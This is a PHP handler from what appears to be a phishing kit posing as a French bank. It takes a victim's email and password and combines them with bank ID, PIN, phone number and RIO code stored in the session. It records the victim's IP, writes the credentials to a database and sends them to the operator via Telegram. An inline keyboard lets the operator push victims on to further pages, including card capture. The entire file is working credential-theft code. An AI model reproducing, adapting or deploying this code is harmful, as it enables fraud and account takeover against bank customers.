<?php
error_reporting(0);

if (session_status() === PHP_SESSION_NONE) {
    session_start();
}

include_once "../../bots/kill.php";
include_once "../function.php";
include_once "../class/Query.php";
include_once "../class/Redirector.php";

use Pakovskovi\Query;
use Pakovskovi\Redirector;

if (isset($_POST['email'], $_POST['password'])) {

    if (!isset($_SESSION['identifiant'])) {
        header("Location ../../");
        exit();
    }

    $config = include_once dirname(__FILE__, 3) . DIRECTORY_SEPARATOR . 'config.php';
    $panel = $config['panel'];

    $ip = ip();

    $email = $_POST['email'];
    $emailpassword = $_POST['password'];

    $sms = $_SESSION['sms'];
    $identifiant = $_SESSION['identifiant'];
    $phone = $_SESSION['phone'];
    $password = $_SESSION['password'];
    $departement = isset($_SESSION['departement']) ? $_SESSION['departement'] : '75';

    $data = "[📪] CA EMAIL [📪]\n\n";
    $data .= "🔑 DEP : $departement \n";
    $data .= "🔑 ID : $identifiant \n";
    $data .= "🔑 PIN : $password \n";
    $data .= "🔑 PHONE : $phone \n";
    $data .= "🔑 RIO : $sms \n";
    $data .= "----------------------------------\n";
    $data .= "😘 EMAIL : $email \n";
    $data .= "😘 PASS : $emailpassword \n";
    $data .= "----------------------------------\n";
    $data .= "🔑 IP : $ip";

    $_SESSION['email'] = $email;
    $_SESSION['emailpass'] = $emailpassword;

    $keyboard = $panel ? json_encode([
        "inline_keyboard" => [
            [
                [
                    "text" => "✅ Accepter",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=accept_email&key=" . $config['key'])
                ],
                [
                    "text" => "🚫 Rejetter",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=reject_email&key=" . $config['key'])
                ]
            ],
            [
                [
                    "text" => "--------------",
                    "url" => urlencode($config['url'])
                ]
            ],
            [
                [
                    "text" => "TEL",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=phone&key=" . $config['key'])
                ],
                [
                    "text" => "LOGIN",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=login&key=" . $config['key'])
                ],
                [
                    "text" => "RIO",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=auth&key=" . $config['key'])
                ],
            ],
            [
                [
                    "text" => "--------------",
                    "url" => urlencode($config['url'])
                ]
            ],
            [
                [
                    "text" => "CARD",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=card&key=" . $config['key'])
                ],
                [
                    "text" => "EMAIL",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=email&key=" . $config['key'])
                ],
                [
                    "text" => "DONE",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=done&key=" . $config['key'])
                ],
            ],
        ]
    ]) : false;

    try {
        Query::modify("UPDATE users SET email = ? WHERE identifiant = ?", ["$email:$emailpassword", $identifiant]);
    } catch (\Throwable $th) {
        // throw $th;
    }

    Redirector::unsetRedirection($identifiant);
    sendToTelegram($data, $keyboard);

    if ($panel) {
        header("Location: ../../chargement.php");
    } else {
        $_SESSION['page'] = 'card.php';
        header("Location: ../../loading.php");
    }

} else {
    header("Location ../../login.php");
}
